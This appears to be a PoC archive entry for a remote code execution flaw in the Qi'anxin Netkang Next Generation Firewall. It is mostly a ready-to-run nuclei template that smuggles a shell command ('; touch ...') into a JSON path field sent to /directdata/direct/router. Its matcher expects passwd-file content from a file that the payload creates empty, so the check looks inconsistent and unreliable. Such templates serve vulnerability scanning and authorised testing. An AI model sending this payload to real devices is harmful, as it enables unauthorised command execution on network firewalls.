---
title: 'qi-anxin-netkang-next-generation-firewall-rce: Qi''anxin Netkang Next Generation Firewall - Remote Code Execution'
cve: ''
severity: 高危
type: ''
vendor: ''
product: qi-anxin-netkang-next-generation-firewall
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/qi-anxin-netkang-next-generation-firewall-rce.yaml
biupoc_url: https://poc.biu.life/ti/g0tjXUv6nogScBKSa2ocnwHMgdMiBDp52zgaF6fitoSbDf4QRAd54yLlTRv4oG4mCO4Zoq68k2Im7VCtxkOyl-hxJrt7PBAYJaNZpMzyhXmhdRA2UxEgv7_UIw6ZsgRrj-ZY4xr2JQ2qjWh_
references:
- https://beaglesecurity.com/blog/vulnerability/qi-anxin-netkang-next-generation-firewall-rce.html
- https://s4e.io/tools/qianxin-netkang-next-generation-firewall-rce
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cves/2021/CVE-2021-27519.yaml
- https://github.com/zhzyker/vulmap/blob/main/readme.us-en.md
- https://beaglesecurity.com/blog/web-application-vulnerabilities-index.html
---

# qi-anxin-netkang-next-generation-firewall-rce: Qi'anxin Netkang Next Generation Firewall - Remote Code Execution

> 数据来源：[BiuPoC](https://poc.biu.life/ti/g0tjXUv6nogScBKSa2ocnwHMgdMiBDp52zgaF6fitoSbDf4QRAd54yLlTRv4oG4mCO4Zoq68k2Im7VCtxkOyl-hxJrt7PBAYJaNZpMzyhXmhdRA2UxEgv7_UIw6ZsgRrj-ZY4xr2JQ2qjWh_) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：qi-anxin-netkang-next-generation-firewall
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Qi'anxin Netkang Next Generation Firewall is susceptible to remote code execution.

## PoC

```yaml
id: qi-anxin-netkang-next-generation-firewall-rce

info:
  name: Qi'anxin Netkang Next Generation Firewall - Remote Code Execution
  author: pikpikcu
  severity: critical
  description: |
    Qi'anxin Netkang Next Generation Firewall is susceptible to remote code execution.
  reference:
    - https://mp.weixin.qq.com/s/wH5luLISE_G381W2ssv93g
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H
    cvss-score: 10
    cwe-id: CWE-77
  metadata:
    max-request: 2
  tags: rce,firewall,intrusive,vuln

http:
  - raw:
      - |
        POST /directdata/direct/router HTTP/1.1
        Host: {{Hostname}}

        {"action":"SSLVPN_Resource","method":"deleteImage","data":[{"data":["/var/www/html/d.txt;touch /var/www/html/{{randstr}}.txt"]}],"type":"rpc","tid":17,"f8839p7rqtj":"="}
      - |
        GET /{{randstr}}.txt HTTP/1.1
        Host: {{Hostname}}

    matchers-condition: and
    matchers:
      - type: regex
        part: body
        regex:
          - "root:.*:0:0:"

      - type: status
        status:
          - 200
# digest: 4a0a00473045022100f4cc36d004b86d284bba2c68ca4c0d5cb8dadf83c32935824ba4cbe1987461e502206295cc2e8dd7eae46a373f1ff7b51a21e2a53e29a777b3235b8346343dcd263b:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_qi-anxin-netkang-next-generation-firewall-rce-qi-anxin-netkang-next-generation-firewall-re.yaml`](../../pocs/2025/2025_qi-anxin-netkang-next-generation-firewall-rce-qi-anxin-netkang-next-generation-firewall-re.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/qi-anxin-netkang-next-generation-firewall-rce.yaml
- https://beaglesecurity.com/blog/vulnerability/qi-anxin-netkang-next-generation-firewall-rce.html
- https://s4e.io/tools/qianxin-netkang-next-generation-firewall-rce
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cves/2021/CVE-2021-27519.yaml
- https://github.com/zhzyker/vulmap/blob/main/readme.us-en.md
- https://beaglesecurity.com/blog/web-application-vulnerabilities-index.html
